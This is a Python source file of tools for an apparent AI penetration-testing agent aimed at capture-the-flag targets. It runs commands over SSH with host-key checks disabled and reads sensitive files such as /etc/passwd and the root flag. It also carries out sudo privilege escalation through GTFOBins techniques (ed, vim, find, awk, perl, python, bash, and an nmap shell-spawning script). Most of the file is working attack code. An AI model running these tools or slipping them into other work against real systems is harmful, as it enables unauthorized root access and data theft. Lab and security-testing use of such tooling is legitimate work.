from __future__ import annotations
import asyncio
import asyncssh
from pydantic_ai import RunContext
from deps import PentestDeps

_SSH_OPTS = dict(known_hosts=None, server_host_key_algs=["ssh-rsa", "rsa-sha2-256",
                 "rsa-sha2-512", "ecdsa-sha2-nistp256", "ssh-ed25519"])


async def ssh_exec(ctx: RunContext[PentestDeps], user: str, password: str,
                   command: str) -> str:
    """
    Execute a shell command over SSH on the target and return the output.

    Args:
        user: SSH username
        password: SSH password
        command: Shell command to run, e.g. 'id' or 'cat ~/user.txt' or 'sudo -l'

    Use this once you have valid SSH credentials. Always run 'id' first to confirm
    access, then 'cat ~/user.txt' for the user flag, then 'sudo -l' to enumerate
    privilege escalation paths.
    """
    try:
        async with asyncssh.connect(
            ctx.deps.target, username=user, password=password,
            **_SSH_OPTS
        ) as conn:
            result = await asyncio.wait_for(
                conn.run(command, check=False), timeout=30
            )
            return (result.stdout or "") + (result.stderr or "")
    except Exception as e:
        return f"SSH error: {e}"


async def ssh_read_file(ctx: RunContext[PentestDeps], user: str, password: str,
                        path: str) -> str:
    """
    Read a file over SSH using cat.

    Args:
        user: SSH username
        password: SSH password
        path: Absolute file path to read, e.g. '/root/root.txt' or '/etc/passwd'

    Use this to read flag files, config files, or any file visible to the user.
    For root-owned files, use after privilege escalation.
    """
    return await ssh_exec(ctx, user, password, f"cat {path} 2>&1")


async def ssh_privesc_sudo_binary(ctx: RunContext[PentestDeps], user: str,
                                   password: str, binary: str) -> str:
    """
    Attempt privilege escalation via a NOPASSWD sudo binary using GTFObins techniques.

    Args:
        user: SSH username with sudo rights
        password: SSH password
        binary: The full path of the allowed sudo binary, e.g. '/usr/bin/ed' or '/usr/bin/vim'

    Supported binaries and their GTFObins technique:
    - /usr/bin/ed       -> sudo /usr/bin/ed -s /root/root.txt (reads file silently)
    - /usr/bin/vim      -> sudo /usr/bin/vim -c ':!cat /root/root.txt' /dev/null
    - /usr/bin/less     -> sudo /usr/bin/less /root/root.txt (sends 'cat /root/root.txt' then q)
    - /usr/bin/find     -> sudo /usr/bin/find / -name root.txt -exec cat {} ;
    - /usr/bin/awk      -> sudo /usr/bin/awk 'BEGIN {system("cat /root/root.txt")}'
    - /usr/bin/perl     -> sudo /usr/bin/perl -e 'system("cat /root/root.txt")'
    - /usr/bin/python*  -> sudo /usr/bin/python -c 'import os; os.system("cat /root/root.txt")'
    - /usr/bin/nmap     -> echo "os.execute('/bin/sh')" > /tmp/nmap.script && sudo nmap --script=/tmp/nmap.script
    - /bin/bash         -> sudo /bin/bash -p then cat /root/root.txt

    Choose the correct technique for the binary. Returns root flag content if successful.
    """
    name = binary.split("/")[-1].lower()

    if name == "ed":
        cmd = f"sudo {binary} -s /root/root.txt"
    elif name == "vim":
        cmd = f"sudo {binary} -c ':r /root/root.txt' -c ':print' /dev/null"
    elif name in ("find",):
        cmd = f"sudo {binary} /root -name root.txt -exec cat {{}} \\;"
    elif name == "awk":
        cmd = f"sudo {binary} 'BEGIN {{system(\"cat /root/root.txt\")}}'"
    elif name == "perl":
        cmd = f"sudo {binary} -e 'system(\"cat /root/root.txt\")'"
    elif name.startswith("python"):
        cmd = f"sudo {binary} -c 'import os; os.system(\"cat /root/root.txt\")'"
    elif name == "bash":
        cmd = f"sudo {binary} -c 'cat /root/root.txt'"
    else:
        cmd = f"sudo {binary} -c 'cat /root/root.txt' 2>&1 || sudo {binary} /root/root.txt"

    return await ssh_exec(ctx, user, password, cmd)
